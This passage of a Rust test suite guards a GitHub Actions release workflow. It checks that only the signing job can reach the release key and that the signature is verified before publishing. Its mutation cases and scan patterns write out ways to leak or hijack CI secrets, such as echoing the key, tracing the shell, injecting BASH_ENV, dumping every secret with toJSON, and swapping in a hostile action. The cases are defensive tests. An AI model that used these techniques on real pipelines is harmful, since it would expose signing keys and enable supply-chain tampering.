    /// Whether each line of `jobs` with exactly two spaces is a comment or a plain `name:`, each name
    /// once. So no job has a name in quotes, an explicit key or a body on its line.
    fn plain_jobs(jobs: &str) -> bool {
        let mut seen = Vec::new();
        jobs.split('\n')
            .filter_map(|line| line.strip_prefix("  "))
            .filter(|rest| !rest.trim().is_empty() && !rest.starts_with([' ', '#']))
            .all(|rest| {
                let plain = rest.strip_suffix(':').is_some_and(|name| {
                    name.chars()
                        .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
                });
                let new = !seen.contains(&rest);
                seen.push(rest);
                plain && new
            })
    }

    /// What in the workflow file `name` can reach the release key outside the job `sign` of release.yml.
    fn reaches_the_key(name: &str, text: &str) -> Vec<String> {
        let mut rest = text.to_owned();
        let (top, jobs) = at_jobs(text);
        if name == "release.yml"
            && let Some(sign) = block(jobs, "  sign:")
        {
            rest = format!("{top}{}", jobs.replacen(&sign, "", 1));
        }
        let mut found = Vec::new();
        let mut rule = |broken: bool, what: &str| {
            if broken {
                found.push(format!("{name} has {what}"));
            }
        };
        // A letter of a name can stand as an escape, and a CR alone ends a line of YAML.
        rule(
            ["\\u", "\\U", "\\x"].iter().any(|form| rest.contains(form)),
            "an escape of a letter",
        );
        rule(rest.contains('\r'), "a carriage return");
        // The word and the bare secrets, whatever stands between a key and its value. A comment may
        // name both.
        let lines = flat(&code(&rest));
        rule(lines.contains("environment"), "the word environment");
        rule(
            lines.split("secrets").skip(1).any(|after| {
                !after.strip_prefix('.').is_some_and(|name| {
                    name.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_')
                })
            }),
            "a use of the secrets with no name",
        );
        // A called workflow is a job that this test does not read. A comment behind a key goes first.
        let bare = code(&rest)
            .split('\n')
            .map(|line| line.split(" #").next().unwrap_or_default())
            .collect::<Vec<_>>()
            .join("\n");
        rule(
            flat(&bare).split("uses:").skip(1).any(|value| {
                let value = value.split(':').next().unwrap_or_default();
                value.contains(".github/workflows/")
            }),
            "a call of a workflow",
        );
        let flat = flat(&rest);
        for (word, what) in [
            ("release_signing_key", "the name of the release key"),
            ("environment:", "an environment"),
            ("bash_env", "BASH_ENV"),
            ("tojson(secrets", "every secret at once"),
            ("secrets[", "a secret by an index"),
            ("secrets:inherit", "a call with every secret"),
        ] {
            rule(flat.contains(word), what);
        }
        found
    }

    /// The rules of the signature that the text of release.yml breaks. They hold the workflow against a
    /// change by mistake. A person who can change the workflow can change this test too, and against that
    /// person the approval of the environment and the review of the difference stand.
    fn broken_rules_of_the_signature(workflow: &str) -> Vec<String> {
        let mut broken = reaches_the_key("release.yml", workflow);
        let expected = |text: &str| {
            ACTIONS
                .iter()
                .fold(text.to_owned(), |text, (word, action)| {
                    text.replace(word, action)
                })
        };
        let (_, jobs) = at_jobs(workflow);
        if !plain_jobs(jobs) {
            broken.push("a line of the jobs that is no plain name, or a name twice".to_owned());
        }
        match block(jobs, "  sign:") {
            None => broken.push("no job sign".to_owned()),
            Some(job) => broken.extend(
                difference(&job, &expected(SIGN_JOB)).map(|at| format!("another job sign, {at}")),
            ),
        }
        // An env or defaults up here reach every job.
        if keys(workflow, 0) != ["name", "on", "permissions", "concurrency", "jobs"] {
            broken.push("another key of the workflow".to_owned());
        }
        // The check with the public key, by a job without the private one, before anything is written. A
        // key of the job can also stand after its steps.
        let Some(publish) = block(jobs, "  publish:") else {
            broken.push("no job publish".to_owned());
            return broken;
        };
        if keys(&publish, 4)
            != [
                "name",
                "needs",
                "if",
                "runs-on",
                "timeout-minutes",
                "permissions",
                "concurrency",
                "env",
                "steps",
            ]
        {
            broken.push("another key of publish".to_owned());
        }
        let Some(check) = block(&publish, "      - name: Check the signature") else {
            broken.push("no check of the signature".to_owned());
            return broken;
        };
        let start = publish.find(&check).unwrap_or_default();
        broken.extend(
            difference(&publish[..start + check.len()], &expected(PUBLISH_TO_CHECK))
                .map(|at| format!("another start of publish, {at}")),
        );
        // A step with a condition can run after a check that failed. Only the last one has one.
        let conditions = flat(&code(&publish[start..])).matches("if:").count();
        let last = steps(&publish).pop().unwrap_or_default();
        if conditions != 1 || !last.contains("\n        if: always()\n") {
            broken.push("a step after the check of the signature has a condition".to_owned());
        }
        broken
    }

    /// `release.yml` keeps the rules of the signature, and no other workflow can reach the key.
    #[test]
    fn the_job_that_signs_keeps_its_rules() {
        let none = Vec::<String>::new();
        assert_eq!(broken_rules_of_the_signature(&release_workflow()), none);
        let mut others = 0;
        for entry in std::fs::read_dir(root().join(".github/workflows")).expect("the workflows") {
            let path = entry.expect("an entry").path();
            let name = path
                .file_name()
                .and_then(|name| name.to_str())
                .expect("a name");
            if name == "release.yml" || ![".yml", ".yaml"].iter().any(|end| name.ends_with(end)) {
                continue;
            }
            let text = std::fs::read_to_string(&path).expect("a workflow");
            assert_eq!(reaches_the_key(name, &text), none);
            others += 1;
        }
        assert!(others >= 5, "only {others} other workflows were read");
    }

    /// Each rule of the signature finds the change that breaks it, in each form of YAML that hid one.
    #[test]
    fn a_broken_rule_of_the_signature_is_found() {
        const SIGN: &str = "another job sign, ";
        const START: &str = "another start of publish, ";
        const NAMES: &str = "a line of the jobs that is no plain name, or a name twice";
        const LATE: &str = "a step after the check of the signature has a condition";
        let workflow = release_workflow();
        let sign = block(&workflow, "  sign:").expect("the job sign");
        let publish = block(&workflow, "  publish:").expect("the job publish");
        let check = block(&publish, "      - name: Check the signature").expect("the check");
        let edit = |part: &str, from: &str, to: &str| {
            assert!(part.contains(from), "no `{from}`");
            workflow.replacen(part, &part.replacen(from, to, 1), 1)
        };
        let in_sign = |from: &str, to: &str| edit(&sign, from, to);
        let after_sign = |text: &str| workflow.replacen(&sign, &format!("{sign}{text}"), 1);
        let in_publish = |from: &str, to: &str| edit(&publish, from, to);
        let in_check = |from: &str, to: &str| edit(&check, from, to);
        let job = |text: &str| workflow.replacen("\njobs:\n", &format!("\njobs:\n{text}"), 1);
        let steps = "    steps:\n";
        let upload = "      - name: Upload the signature\n";
        let signs = "          openssl pkeyutl -sign";
        let secret = "KEY: ${{ secrets.RELEASE_SIGNING_KEY }}";
        let sums = "          SUMS: ${{ needs.build.outputs.sums }}\n";
        let name = "      - name: Check the signature\n";
        let checkout = format!("actions/checkout@{}", "a".repeat(40));
        let cases: Vec<(&str, String, &str)> = vec![
            // The commands and the steps.
            (
                "a checkout",
                in_sign(
                    steps,
                    &format!("{steps}      - name: Check out\n        uses: {checkout}\n"),
                ),
                SIGN,
            ),
            (
                "a step with no name",
                in_sign(
                    upload,
                    &format!("      - run: |\n          ./x\n\n{upload}"),
                ),
                SIGN,
            ),
            (
                "a last step with no name",
                after_sign("      - run: ./x\n"),
                SIGN,
            ),
            (
                "a step in the flow form",
                after_sign("      - {name: x, run: ./x}\n"),
                SIGN,
            ),
            (
                "a step below a dash alone",
                after_sign("      -\n          name: x\n          run: ./x\n"),
                SIGN,
            ),
            (
                "a step behind a comment and a blank line",
                after_sign("\n  # Publication\n      - run: ./x\n"),
                SIGN,
            ),
            (
                "a script of the repository",
                in_sign(
                    signs,
                    &format!("          packaging/release/sign.sh\n{signs}"),
                ),
                SIGN,
            ),
            (
                "a trace",
                in_sign(signs, &format!("          set -x\n{signs}")),
                SIGN,
            ),
            (
                "the key in the log",
                in_sign(signs, &format!("          echo \"$KEY\"\n{signs}")),
                SIGN,
            ),
            (
                "the key on the disk",
                in_sign("<(printf '%s\\n' \"$KEY\")", "key.pem"),
                SIGN,
            ),
            (
                "the key in the environment of openssl",
                in_sign("          export -n KEY\n", ""),
                SIGN,
            ),
            (
                "no refusal of an empty key",
                in_sign("|| { echo", "|| true || { echo"),
                SIGN,
            ),
            (
                "no comparison of the list",
                in_sign(" | sha256sum --check --strict", ""),
                SIGN,
            ),
            (
                "an expression in a script",
                in_sign("echo \"$SUMS ", "echo \"${{ needs.build.outputs.sums }} "),
                SIGN,
            ),
            (
                "an expression in a comment of a script",
                in_sign(
                    signs,
                    &format!("          # ${{{{ github.ref_name }}}}\n{signs}"),
                ),
                SIGN,
            ),
            (
                "a changed comment",
                in_sign(
                    "# The list is the one of `build`",
                    "# The list is one of `build`",
                ),
                SIGN,
            ),
            // The actions.
            (
                "an action of the repository",
                in_sign(
                    "uses: actions/upload-artifact@",
                    "uses: ./.github/actions/upload@",
                ),
                SIGN,
            ),
            (
                "an action by its tag",
                in_sign("cf430e030ddbb5b0abf93d22962f4752f3646cd9", "v7"),
                SIGN,
            ),
            (
                "an action at another commit",
                in_sign("cf430e030ddbb5b0abf93d22962f4752f3646cd9", &"b".repeat(40)),
                SIGN,
            ),
            (
                "an action on the next line",
                in_sign(
                    "uses: actions/upload-artifact@",
                    "uses:\n          evil/action@",
                ),
                SIGN,
            ),
            // The runner, the environment, the rights and the other keys of the job.
            (
                "the runner of the maintainer",
                in_sign("ubuntu-24.04", "self-hosted"),
                SIGN,
            ),
            (
                "the newest runner",
                in_sign("ubuntu-24.04", "ubuntu-latest"),
                SIGN,
            ),
            (
                "no environment",
                in_sign("    environment: release\n", ""),
                SIGN,
            ),
            (
                "another environment",
                in_sign("environment: release", "environment: test"),
                SIGN,
            ),
            (
                "a write right",
                in_sign("permissions: {}", "permissions:\n      contents: write"),
                SIGN,
            ),
            (
                "a read right",
                in_sign("permissions: {}", "permissions: read-all"),
                SIGN,
            ),
            (
                "the key for the whole job",
                in_sign(steps, &format!("    env:\n      {secret}\n{steps}")),
                SIGN,
            ),
            (
                "an env after the steps",
                after_sign("    env:\n      BASH_ENV: ./x\n"),
                SIGN,
            ),
            (
                "a container after the steps",
                after_sign("    container: x\n"),
                SIGN,
            ),
            (
                "defaults after the steps",
                after_sign("    defaults: {run: {shell: ./x}}\n"),
                SIGN,
            ),
            (
                "a job of another name",
                in_sign("  sign:\n", "  signs:\n"),
                "no job sign",
            ),
            // The keys of a step.
            (
                "BASH_ENV in the step before",
                in_sign(sums, &format!("{sums}          BASH_ENV: $(./x)\n")),
                SIGN,
            ),
            (
                "an env at the upload",
                in_sign(
                    "        id: upload-signature\n",
                    "        id: upload-signature\n        env:\n          NODE_OPTIONS: x\n",
                ),
                SIGN,
            ),
            (
                "the key in the step before",
                in_sign(sums, &format!("{sums}          {secret}\n")),
                SIGN,
            ),
            (
                "another secret beside it",
                in_sign(
                    secret,
                    &format!("{secret}\n          TOKEN: ${{{{ secrets.OTHER }}}}"),
                ),
                SIGN,
            ),
            (
                "another shell",
                in_sign(
                    "        run: |\n",
                    "        shell: ./x {0}\n        run: |\n",
                ),
                SIGN,
            ),
            (
                "a failure that passes",
                in_sign(
                    "        env:\n",
                    "        continue-on-error: true\n        env:\n",
                ),
                SIGN,
            ),
            // The key in another place of release.yml.
            (
                "an env for every job",
                workflow.replacen("\njobs:\n", "\nenv:\n  A: x\njobs:\n", 1),
                "another key of the workflow",
            ),
            (
                "an env for every job, in quotes",
                workflow.replacen("\njobs:\n", "\n\"env\":\n  A: x\njobs:\n", 1),
                "another key of the workflow",
            ),
            (
                "the key in publish",
                in_publish("    env:\n", &format!("    env:\n      {secret}\n")),
                "release.yml has the name of the release key",
            ),
            (
                "the key in another job, in lower case",
                job("  other:\n    env:\n      A: ${{ secrets.release_signing_key }}\n"),
                "release.yml has the name of the release key",
            ),
            (
                "another job in the environment",
                job("  other:\n    environment: release\n"),
                "release.yml has an environment",
            ),
            (
                "every secret in another job",
                job("  other:\n    env:\n      A: ${{ toJSON( secrets ) }}\n"),
                "release.yml has every secret at once",
            ),
            // The later check.
            (
                "a publication that does not wait",
                in_publish("macos, sign]", "macos]"),
                START,
            ),
            (
                "a container for publish, after the steps",
                workflow.replacen(&publish, &format!("{publish}    container: x\n"), 1),
                "another key of publish",
            ),
            (
                "BASH_ENV in publish",
                in_publish("      LC_ALL: C\n", "      LC_ALL: C\n      BASH_ENV: x\n"),
                "release.yml has BASH_ENV",
            ),
            (
                "no later check",
                workflow.replacen(&check, "", 1),
                "no check of the signature",
            ),
            (
                "a check that is off",
                in_check(name, &format!("{name}        if: false\n")),
                START,
            ),
            (
                "a check that is off, by a key in quotes",
                in_check(name, &format!("{name}        'if': ${{{{ false }}}}\n")),
                START,
            ),
            (
                "a check that can fail, by a key in quotes",
                in_check(
                    name,
                    &format!("{name}        \"continue-on-error\": true\n"),
                ),
                START,
            ),
            (
                "a check with no command",
                in_check("          \"$HELPER\"", "          echo \"$HELPER\""),
                START,
            ),
            (
                "a login before the check",
                in_publish(
                    name,
                    &format!("      - run: skopeo login ghcr.io\n\n{name}"),
                ),
                START,
            ),
            (
                "a token before the check",
                in_publish(
                    name,
                    &format!("      - run: ./x ${{{{ github['token'] }}}}\n\n{name}"),
                ),
                START,
            ),
            (
                "another action before the check",
                in_publish(name, &format!("      - \"uses\": {checkout}\n\n{name}")),
                START,
            ),
            (
                "a stage before the check",
                in_publish(
                    name,
                    &format!("      - run: $HELPER release publish\n\n{name}"),
                ),
                START,
            ),
            (
                "a helper of another path before the check",
                in_publish(
                    name,
                    &format!("      - run: echo \"HELPER=./x\" >> \"$GITHUB_ENV\"\n\n{name}"),
                ),
                START,
            ),
            // The real job has the check off, and a text above the jobs has the job as it was.
            (
                "a copy of publish above the jobs",
                in_check(name, &format!("{name}        'if': ${{{{ false }}}}\n")).replacen(
                    "name: Release\n",
                    &format!("name: |\n  x\n{publish}"),
                    1,
                ),
                START,
            ),
            (
                "a copy of sign above the jobs",
                in_sign(signs, &format!("          set -x\n{signs}")).replacen(
                    "name: Release\n",
                    &format!("name: |\n  x\n{sign}"),
                    1,
                ),
                SIGN,
            ),
            (
                "a job by an explicit key",
                job("  ? other\n  :\n    runs-on: x\n"),
                NAMES,
            ),
            (
                "a job in quotes",
                job("  \"other\":\n    runs-on: x\n"),
                NAMES,
            ),
            ("a job on its line", job("  other: {runs-on: x}\n"), NAMES),
            ("a job twice", after_sign(&format!("\n{sign}")), NAMES),
            (
                "a draft whatever the check says",
                in_publish(
                    "      - name: Publish the draft\n",
                    "      - name: Publish the draft\n        'if': always()\n",
                ),
                LATE,
            ),
        ];
        for (name, text, why) in cases {
            assert_ne!(text, workflow, "{name}: nothing changed");
            let broken = broken_rules_of_the_signature(&text);
            assert!(
                broken.iter().any(|rule| rule.starts_with(why)),
                "{name}: {broken:?}"
            );
        }
    }

    /// The scan of a workflow finds each form that can reach the key, whatever the name of the file.
    #[test]
    fn a_workflow_that_reaches_the_release_key_is_found() {
        for (text, what) in [
            ("environment: release", "an environment"),
            ("environment: \"release\"", "an environment"),
            ("\"environment\" : release", "an environment"),
            ("environment:\n      name: release", "an environment"),
            ("environment: {name: release}", "an environment"),
            ("? environment\n    : release", "an environment"),
            ("environment: ${{ inputs.where }}", "an environment"),
            ("\"environ\\\n      ment\": release", "an environment"),
            ("\"environ\\x6dent\": release", "an escape of a letter"),
            ("\"environ\\u006dent\": release", "an escape of a letter"),
            ("a: x\r    environment: release", "a carriage return"),
            (
                "env: {A: \"${{ secrets.Release_Signing_Key }}\"}",
                "the name of the release key",
            ),
            (
                "env: {A: \"${{ secrets['RELEASE_SIGNING_KEY'] }}\"}",
                "a secret by an index",
            ),
            (
                "env: {A: \"${{ secrets[ matrix.name ] }}\"}",
                "a secret by an index",
            ),
            (
                "env: {A: \"${{ toJson( secrets ) }}\"}",
                "every secret at once",
            ),
            (
                "env: {A: \"${{ toJSON((secrets)) }}\"}",
                "a use of the secrets with no name",
            ),
            (
                "env: {A: \"${{ join(secrets.*, ',') }}\"}",
                "a use of the secrets with no name",
            ),
            ("secrets: inherit", "a call with every secret"),
            ("\"secrets\":\n      'inherit'", "a call with every secret"),
            ("env: {BASH_ENV: x}", "BASH_ENV"),
            ("? environment # x\n    : release", "the word environment"),
            ("environment # x\n      : release", "the word environment"),
            (
                "uses: ./.github/workflows/called.yml\n    secrets: # all\n      inherit",
                "a use of the secrets with no name",
            ),
            (
                "uses: ./.github/workflows/called.yml\n    secrets: # all\n      inherit",
                "a call of a workflow",
            ),
            (
                "\"uses\": # a: b\n      'o/r/.github/workflows/called.yml@v1'",
                "a call of a workflow",
            ),
        ] {
            for file in ["other.yml", "other.yaml", "release.yml"] {
                let text = format!("on: push\njobs:\n  other:\n    {text}\n");
                let found = reaches_the_key(file, &text);
                assert!(
                    found.contains(&format!("{file} has {what}")),
                    "{text}: {found:?}"
                );
            }
        }
        let fine = "on: push\njobs:\n  a:\n    env:\n      # The environment of the secrets.\n      A: ${{ secrets.OTHER || github.token }}\n";
        assert_eq!(reaches_the_key("other.yml", fine), Vec::<String>::new());
    }

    /// The job `list` holds the payload to the plan before `sign` starts: after every test, for a tag
    /// alone, with no right and no secret. It hands on `SHA256SUMS` alone.
    #[test]
    fn the_list_is_checked_before_the_job_that_signs() {
        let workflow = release_workflow();
        let job = job_of(&workflow, "list");
        for line in [
            "    needs: [plan, build, image, unit, installer, oldest-libc, macos]",
            "    runs-on: ubuntu-24.04",
            "    permissions: {}",
            "      list-artifact-id: ${{ steps.upload-list.outputs.artifact-id }}",
        ] {
            assert!(
                job.lines().any(|found| found == line),
                "list lacks `{line}`"
            );
        }
        assert!(!job.contains("secrets.") && !job.contains("environment:"));
        assert_eq!(
            names(&job),
            [
                "Name the files",
                "Download the plan",
                "Download the helper",
                "Download the payload",
                "Check the helper",
                "Check the release key",
                "Check the payload",
                "Upload the list",
            ]
        );
        for (name, id) in [
            ("Download the plan", "plan.outputs.plan-artifact-id"),
            ("Download the helper", "plan.outputs.helper-artifact-id"),
            ("Download the payload", "build.outputs.payload-artifact-id"),
        ] {
            let line = format!("artifact-ids: ${{{{ needs.{id} }}}}");
            assert!(
                with(&job, name).contains(&line),
                "{name} takes another artifact"
            );
        }
        let upload = with(&job, "Upload the list");
        let path = "path: ${{ runner.temp }}/release-payload/SHA256SUMS";
        assert!(upload.contains(&path.to_owned()), "{upload:?}");
        assert_eq!(
            script(&step(&job_of(&workflow, "build"), "Check the helper")),
            script(&step(&job, "Check the helper")),
            "build and list check the helper in two ways"
        );
    }

    /// Runs the steps of the job `name` up to the first failure, and gives the step that failed.
    fn run_job(runner: &Runner, name: &str) -> Option<String> {
        for step in steps(&job_of(&release_workflow(), name)) {
            let name = step.lines().next().unwrap_or_default();
            let name = name.strip_prefix("name: ").unwrap_or(name).to_owned();
            if step.contains("uses: ") {
                runner.download(&name);
            } else if !runner.run(&step) {
                return Some(name);
            }
        }
        None
    }

    /// `list` checks the key of the helper and the payload, and each failure stops it.
    #[test]
    fn a_payload_that_fails_its_check_reaches_no_signature() {
        let Some(runner) = Runner::new() else { return };
        assert_eq!(run_job(&runner, "list"), None);
        let t = runner.temp().display().to_string();
        let sums = runner.vars["SUMS"].clone();
        assert_eq!(
            runner.helper(),
            [
                "release check-key".to_owned(),
                format!(
                    "release check-payload --plan {t}/release-plan/plan.json --payload {t}/release-payload --sums {sums} --image-digest {DIGEST}"
                ),
            ]
        );
        for (name, stop) in [
            ("FAKE_KEY_EXIT", "Check the release key"),
            ("FAKE_PAYLOAD_EXIT", "Check the payload"),
        ] {
            let Some(mut runner) = Runner::new() else {
                return;
            };
            runner.set(name, "1");
            assert_eq!(run_job(&runner, "list").as_deref(), Some(stop), "{name}");
        }
    }

    /// A runner whose `openssl` logs its arguments and its environment, and then is the one of this
    /// host. None on a host other than Linux with no `openssl` that signs with Ed25519.
    fn with_openssl() -> Option<Runner> {
        let runner = Runner::new()?;
        let real = which("openssl").filter(|openssl| {
            let help = Command::new(openssl).args(["pkeyutl", "-help"]).output();
            help.is_ok_and(|help| {
                [help.stdout, help.stderr]
                    .iter()
                    .any(|text| String::from_utf8_lossy(text).contains("-rawin"))
            })
        });
        let Some(real) = real else {
            if cfg!(target_os = "linux") {
                panic!("this Linux host has no openssl with -rawin");
            }
            eprintln!("skipped: no openssl with -rawin on this host");
            return None;
        };
        let text = format!(
            "#!/bin/sh\necho \"$*\" >> \"$FAKE/openssl-args\"\nenv >> \"$FAKE/openssl-env\"\nexec '{}' \"$@\"\n",
            real.display()
        );
        write(&runner.path("bin/openssl"), &text, 0o755);
        Some(runner)
    }

    /// The job `sign`, run with a key of this test, signs the list of the build, and the key is in no
    /// file, on no command line and not in the environment of `openssl`.
    #[test]
    fn the_job_signs_the_list_and_leaves_no_key() {
        let Some(mut runner) = with_openssl() else {
            return;
        };
        let openssl = |args: &[&str]| {
            let out = Command::new("openssl")
                .args(args)
                .current_dir(runner.dir.path())
                .output()
                .expect("openssl starts");
            assert!(out.status.success(), "{out:?}");
            String::from_utf8(out.stdout).expect("text")
        };
        let key = openssl(&["genpkey", "-algorithm", "ed25519"]);
        let secret = key.lines().nth(1).expect("the key").to_owned();
        runner.set("KEY", &key);
        assert_eq!(run_job(&runner, "sign"), None);
        let list = runner.temp().join("release-list");
        let read = |path: PathBuf| std::fs::read(path).expect("a file");
        assert_eq!(read(list.join("SHA256SUMS.sig")).len(), 64);
        // The public half, from the key in memory: `openssl` reads it from a pipe here too.
        let public = Command::new("bash")
            .args(["-c", "openssl pkey -in <(printf '%s' \"$KEY\") -pubout"])
            .env("KEY", &key)
            .output()
            .expect("bash starts");
        assert!(public.status.success(), "{public:?}");
        std::fs::write(runner.path("public.pem"), public.stdout).expect("the public key");
        let verified = Command::new("openssl")
            .args(["pkeyutl", "-verify", "-rawin", "-pubin", "-inkey"])
            .arg(runner.path("public.pem"))
            .arg("-in")
            .arg(runner.path("fake/payload/SHA256SUMS"))
            .arg("-sigfile")
            .arg(list.join("SHA256SUMS.sig"))
            .output()
            .expect("openssl starts");
        assert!(verified.status.success(), "{verified:?}");
        let args = String::from_utf8(read(runner.path("fake/openssl-args"))).expect("text");
        assert!(
            args.starts_with("pkeyutl -sign -rawin -inkey /dev/fd/"),
            "{args}"
        );
        let env = String::from_utf8(read(runner.path("fake/openssl-env"))).expect("text");
        assert!(env.contains("RUNNER_TEMP="), "{env}");
        let mut left = vec![runner.dir.path().to_owned()];
        while let Some(path) = left.pop() {
            if path.is_symlink() {
                continue;
            }
            if path.is_dir() {
                left.extend(
                    std::fs::read_dir(&path)
                        .expect("a directory")
                        .map(|entry| entry.expect("an entry").path()),
                );
                continue;
            }
            let text = String::from_utf8_lossy(&read(path.clone())).into_owned();
            assert!(!text.contains(&secret), "{} has the key", path.display());
        }
    }

    /// A list that is not the one of `build` stops the job before the step of the key. An empty
    /// secret and one that is no key stop that step, with no signature.
    #[test]
    fn a_job_that_cannot_sign_leaves_no_signature() {
        for (name, value, stop) in [
            ("SUMS", "0".repeat(64), "Compare the list"),
            ("SUMS", String::new(), "Compare the list"),
            ("KEY", String::new(), "Sign the list"),
            ("KEY", "no key at all".to_owned(), "Sign the list"),
        ] {
            let Some(mut runner) = with_openssl() else {
                return;
            };
            runner.set("KEY", "no key at all").set(name, &value);
            assert_eq!(
                run_job(&runner, "sign").as_deref(),
                Some(stop),
                "{name}={value}"
            );
            let list = runner.temp().join("release-list");
            assert!(!list.join("SHA256SUMS.sig").exists(), "{name}={value}");
            let asked = runner.path("fake/openssl-args").exists();
            assert_eq!(asked, value == "no key at all", "{name}={value}");
        }
    }

    /// The value of a condition of a job: comparisons with `==`, joined with `&&`, of the names of
    /// `context` with texts. Any other form fails the test.
    fn holds(condition: &str, context: &[(&str, &str)]) -> bool {
        // Each part is read, also after one that does not hold.
        let parts: Vec<bool> = condition
            .split(" && ")
            .map(|part| {
                let (name, value) = part.split_once(" == ").expect("a comparison");
                let value = value
                    .strip_prefix('\'')
                    .and_then(|value| value.strip_suffix('\''))
                    .filter(|value| !value.contains('\''))
                    .expect("a text");
                let (_, found) = context
                    .iter()
                    .find(|(known, _)| *known == name)
                    .unwrap_or_else(|| panic!("the condition reads {name}"));
                *found == value
            })
            .collect();
        parts.into_iter().all(|part| part)
    }

    /// `list`, `sign` and `publish` run for a tag push in this repository alone. A push in a fork, which can set
    /// the variable of the releases and a key of its own, a run by hand and a pull request start none of them.
    #[test]
    fn only_a_push_in_this_repository_signs_and_publishes() {
        let workflow = release_workflow();
        for job in [job_of(&workflow, "list"), job_of(&workflow, "sign"), job()] {
            let conditions: Vec<&str> = job
                .lines()
                .filter_map(|line| line.strip_prefix("    if: "))
                .collect();
            let [condition] = conditions[..] else {
                panic!("the job has other conditions: {conditions:?}");
            };
            for (repository, event, runs) in [
                ("bitcldr/tadoru", "push", true),
                ("someone/tadoru", "push", false),
                ("bitcldr/tadoru", "workflow_dispatch", false),
                ("someone/tadoru", "workflow_dispatch", false),
                ("bitcldr/tadoru", "pull_request", false),
                ("someone/tadoru", "pull_request", false),
            ] {
                let context = [
                    ("github.repository", repository),
                    ("github.event_name", event),
                ];
                assert_eq!(holds(condition, &context), runs, "{event} in {repository}");
            }
        }
        // A pull request does not start the workflow at all.
        let events = &workflow[workflow.find("\non:\n").expect("events")..];
        let events: Vec<&str> = events
            .lines()
            .skip(2)
            .take_while(|line| line.is_empty() || line.starts_with(' ') || line.starts_with('#'))
            .filter_map(|line| line.strip_prefix("  ")?.strip_suffix(':'))
            .filter(|name| !name.starts_with([' ', '#']))
            .collect();
        assert_eq!(events, ["push", "workflow_dispatch"]);
    }

    /// The check of the signature comes before the job downloads gh, installs skopeo or logs in. A
    /// signature that fails it stops the job there. Each stage gets the signature again.
    #[test]
    fn the_signature_is_checked_before_any_download_or_login() {
        let Some(runner) = Runner::new() else { return };
        assert_eq!(runner.job(), None);
        let log = runner.log();
        let t = runner.temp().display().to_string();
        let call = format!(
            "helper release check-signature --plan {t}/release-plan/plan.json --payload {t}/release-payload --sums {} --image-digest {DIGEST} --signature {t}/release-signature/SHA256SUMS.sig",
            runner.vars["SUMS"]
        );
        assert_eq!(log.lines().next(), Some(call.as_str()), "{log}");
        for later in ["curl ", "skopeo ", "helper release publish "] {
            assert!(log.contains(later), "{later}: {log}");
        }
        let Some(mut runner) = Runner::new() else {
            return;
        };
        runner.set("FAKE_SIGNATURE_EXIT", "1");
        assert_eq!(runner.job().as_deref(), Some("Check the signature"));
        assert_eq!(runner.log().lines().count(), 1, "{}", runner.log());
    }

    #[test]
    fn a_job_whose_gates_pass_runs_both_stages_and_removes_its_login() {
        let Some(runner) = Runner::new() else { return };
        assert_eq!(runner.job(), None);
        let temp = runner.temp();
        assert_eq!(
            runner.helper(),
            [
                stage("draft", &runner),
                statements(&runner),
                stage("final", &runner)
            ]
        );
        let log = runner.log();
        assert_eq!(log.matches("curl ").count(), 1, "{log}");
        let tmp = format!("TMPDIR={}/tmp", temp.display());
        assert!(runner.lines("env").contains(&tmp));
        let bin = temp.join("release-bin").display().to_string();
        assert_eq!(runner.lines("path"), [bin]);
        let login = log
            .lines()
            .find(|line| line.starts_with("skopeo login"))
            .expect("a login");
        assert!(
            !login.contains("the-token"),
            "the token is on a command line"
        );
        let password = std::fs::read_to_string(runner.path("fake/password")).expect("stdin");
        assert_eq!(password, "the-token");
        assert!(runner.lines("env").contains(&format!(
            "REGISTRY_AUTH_FILE={}/registry-auth.json",
            temp.display()
        )));
    }

    #[test]
    fn the_summary_names_the_release() {
        let Some(runner) = Runner::new() else {
            return;
        };
        assert_eq!(runner.job(), None);
        let summary = std::fs::read_to_string(runner.temp().join("summary")).expect("a summary");
        assert_eq!(summary, "### Published v0.1.0-alpha.7\n");
        // A helper that fails after the check fails the step.
        let Some(mut runner) = Runner::new() else {
            return;
        };
        runner.set("FAKE_FINAL_EXIT", "1");
        assert_eq!(runner.job().as_deref(), Some("Publish the release"));
    }

    /// The text of a workflow outside its jobs, and each job with its body, by the indent of the
    /// YAML: a job is a key at the indent of the first key under `jobs:`, whatever its width, with
    /// its quotes taken away.
    fn workflow_jobs(text: &str) -> (String, Vec<(String, String)>) {
        let mut top = String::new();
        let mut jobs: Vec<(String, String)> = Vec::new();
        let mut inside = false;
        let mut indent = None;
        for line in text.lines() {
            let trimmed = line.trim_start();
            let width = line.len() - trimmed.len();
            let blank = trimmed.is_empty() || trimmed.starts_with('#');
            if !blank && width == 0 {
                inside = trimmed.trim_end() == "jobs:";
                indent = None;
                top.push_str(line);
                top.push('\n');
                continue;
            }
            if !inside || blank {
                if !inside {
                    top.push_str(line);
                    top.push('\n');
                }
                continue;
            }
            let at = *indent.get_or_insert(width);
            if width == at {
                // A job may stand on its line in full, as `name: { permissions: ... }`: what
                // follows its colon is its body.
                let (key, rest) = trimmed.split_once(':').unwrap_or((trimmed, ""));
                let mut body = rest.trim().to_owned();
                if !body.is_empty() {
                    body.push('\n');
                }
                jobs.push((key.trim().trim_matches(['"', '\'']).to_owned(), body));
            } else if let Some((_, body)) = jobs.last_mut() {
                body.push_str(line);
                body.push('\n');
            }
        }
        (top, jobs)
    }

    /// The rights of the mapping `permissions` of a whole workflow, each as `scope: value`, from the
    /// text outside its jobs. It reads a block and an inline map, with a value on the line of its
    /// scope or on the next one. A form that it does not read is refused, so none passes unread.
    fn rights(top: &str) -> Result<Vec<String>, String> {
        let plain = |line: &str| {
            let line = if line.trim_start().starts_with('#') {
                ""
            } else {
                line.split(" #").next().unwrap_or(line)
            };
            line.replace(['"', '\''], "")
        };
        let mut lines = top.lines();
        let first = lines
            .by_ref()
            .map(plain)
            .find_map(|line| {
                let (key, rest) = line.split_once(':')?;
                (key.trim_end() == "permissions").then(|| rest.to_owned())
            })
            .ok_or("it names no default of its rights")?;
        let rest = lines
            .map(plain)
            .take_while(|line| line.trim().is_empty() || line.starts_with(' '));
        let text = std::iter::once(first)
            .chain(rest)
            .collect::<Vec<_>>()
            .join(" ");
        let text = text.trim();
        let inline = text
            .strip_prefix('{')
            .and_then(|text| text.strip_suffix('}'));
        let spaced = inline.unwrap_or(text).replace(':', " : ").replace(',', " ");
        let words: Vec<&str> = spaced.split_whitespace().collect();
        if words.is_empty() && inline.is_none() {
            return Err("it names no default of its rights".to_owned());
        }
        words
            .chunks(3)
            .map(|part| match part {
                [scope, ":", value @ ("read" | "write" | "none")] => {
